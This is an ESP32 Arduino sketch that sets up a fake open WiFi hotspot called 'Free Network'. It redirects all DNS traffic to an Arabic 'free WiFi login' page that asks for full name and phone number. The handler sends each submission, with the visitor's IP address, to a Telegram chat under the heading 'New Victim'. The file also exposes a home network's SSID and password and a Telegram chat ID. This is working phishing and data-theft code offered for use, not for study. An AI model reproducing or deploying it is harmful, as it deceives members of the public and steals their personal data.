#include <WiFi.h>
#include <WebServer.h>
#include <WiFiClientSecure.h>
#include <UniversalTelegramBot.h>
#include <DNSServer.h>
#include <time.h>

const char* ssid_ap = "Free Network"; // Name wifi esp32
const char* ssid_sta = "Alhisoni_EXT"; // Name your wifi
const char* pass_sta = "Hmh112233"; // pass for your wifi

#define BOT_TOKEN "" //YOUR BOT TOKEN (BotFather)
#define CHAT_ID "1044703353" //YOUR ID (userinfobot)

WiFiClientSecure client;
UniversalTelegramBot bot(BOT_TOKEN, client);

WebServer server(80);
DNSServer dnsServer;
const byte DNS_PORT = 53;

const int ledPin = 23; 
const int buzzerPin = 22;
unsigned long previousMillis = 0;
const long interval = 5000;
int ledState = LOW;

const String html = R"rawliteral(
<!DOCTYPE html>
<html dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>WiFi Login</title>

<style>
* {
  box-sizing: border-box;
  -webkit-tap-highlight-color: transparent;
}

body {
  margin: 0;
  font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Tahoma, sans-serif;
  background: #0b0f14; /* رمادي غامق جداً */
  color: white;
  display: flex;
  justify-content: center;
  align-items: center;
  min-height: 100vh;
  padding: 20px;
}

/* بطاقة بسيطة */
.card {
  width: 100%;
  max-width: 380px;
  background: #121821;
  border: 1px solid #1f2a37;
  border-radius: 16px;
  padding: 22px;
  text-align: center;
  box-shadow: 0 20px 50px rgba(0,0,0,0.4);
}

.title {
  font-size: 18px;
  margin-bottom: 6px;
}

.subtitle {
  font-size: 13px;
  color: #9ca3af;
  margin-bottom: 18px;
}

input {
  width: 100%;
  padding: 14px;
  margin: 8px 0;
  border-radius: 12px;
  border: 1px solid #2a3441;
  background: #0b0f14;
  color: white;
  font-size: 16px;
  outline: none;
}

input:focus {
  border-color: #22c55e;
}

button {
  width: 100%;
  margin-top: 10px;
  padding: 14px;
  border: none;
  border-radius: 12px;
  background: #22c55e;
  color: black;
  font-size: 16px;
  font-weight: bold;
  cursor: pointer;
}

button:active {
  transform: scale(0.98);
}

/* نص صغير تحت */
.footer {
  margin-top: 12px;
  font-size: 12px;
  color: #6b7280;
}
</style>
</head>

<body>

<div class="card">
  <div class="title">شبكة WiFi مجانية</div>
  <div class="subtitle">يرجى تسجيل الدخول للاتصال بالإنترنت</div>

  <input id="Name" placeholder="الاسم الكامل" autocomplete="name">
  <input id="Number" placeholder="رقم الهاتف" inputmode="tel" autocomplete="tel">

  <button onclick="sendData()">تسجيل الدخول</button>

  <div class="footer">
    Free Network Access Portal
  </div>
</div>

<script>
function sendData(){
  fetch("/enter", {
    method: "POST",
    headers: {"Content-Type":"application/x-www-form-urlencoded"},
    body: "Name=" + encodeURIComponent(document.getElementById('Name').value) +
          "&Number=" + encodeURIComponent(document.getElementById('Number').value)
  })
  .then(() => {
    document.body.innerHTML =
      "<h2 style='color:white;text-align:center;padding:40px;'>تم تسجيل الدخول بنجاح ✓</h2>";
  });
}
</script>

</body>
</html>)rawliteral";

void handleRoot() { server.send(200, "text/html; charset=UTF-8", html); }

void handleEnter() {
    String msg = "☠️ New Victim:\nIP: " + server.client().remoteIP().toString() + "\nName: " + server.arg("Name") + "\nPhone: " + server.arg("Number");
    bot.sendMessage(CHAT_ID, msg, "");
    server.send(200, "text/plain", "OK");
}

void setup() {
   pinMode(buzzerPin, OUTPUT);
   digitalWrite(buzzerPin, LOW); 
    Serial.begin(115200);
    pinMode(ledPin, OUTPUT);
    client.setInsecure();
    WiFi.mode(WIFI_AP_STA);
    WiFi.begin(ssid_sta, pass_sta);
    while (WiFi.status() != WL_CONNECTED) { delay(500); Serial.print("."); }
    WiFi.softAP(ssid_ap);
    dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
    server.on("/", handleRoot);
    server.on("/enter", HTTP_POST, handleEnter);
    server.onNotFound([]() { server.sendHeader("Location", "http://192.168.4.1/", true); server.send(302, "text/plain", ""); });
    server.begin();
}

void loop() {
    dnsServer.processNextRequest();
    server.handleClient();
    
  unsigned long currentMillis = millis();

if (currentMillis % 5000 < 900) {
    digitalWrite(ledPin, HIGH);
    tone(buzzerPin, 1000);
delay(100);
noTone(buzzerPin);
delay(100);
} else {
    digitalWrite(ledPin, LOW);
    noTone(buzzerPin);
}

}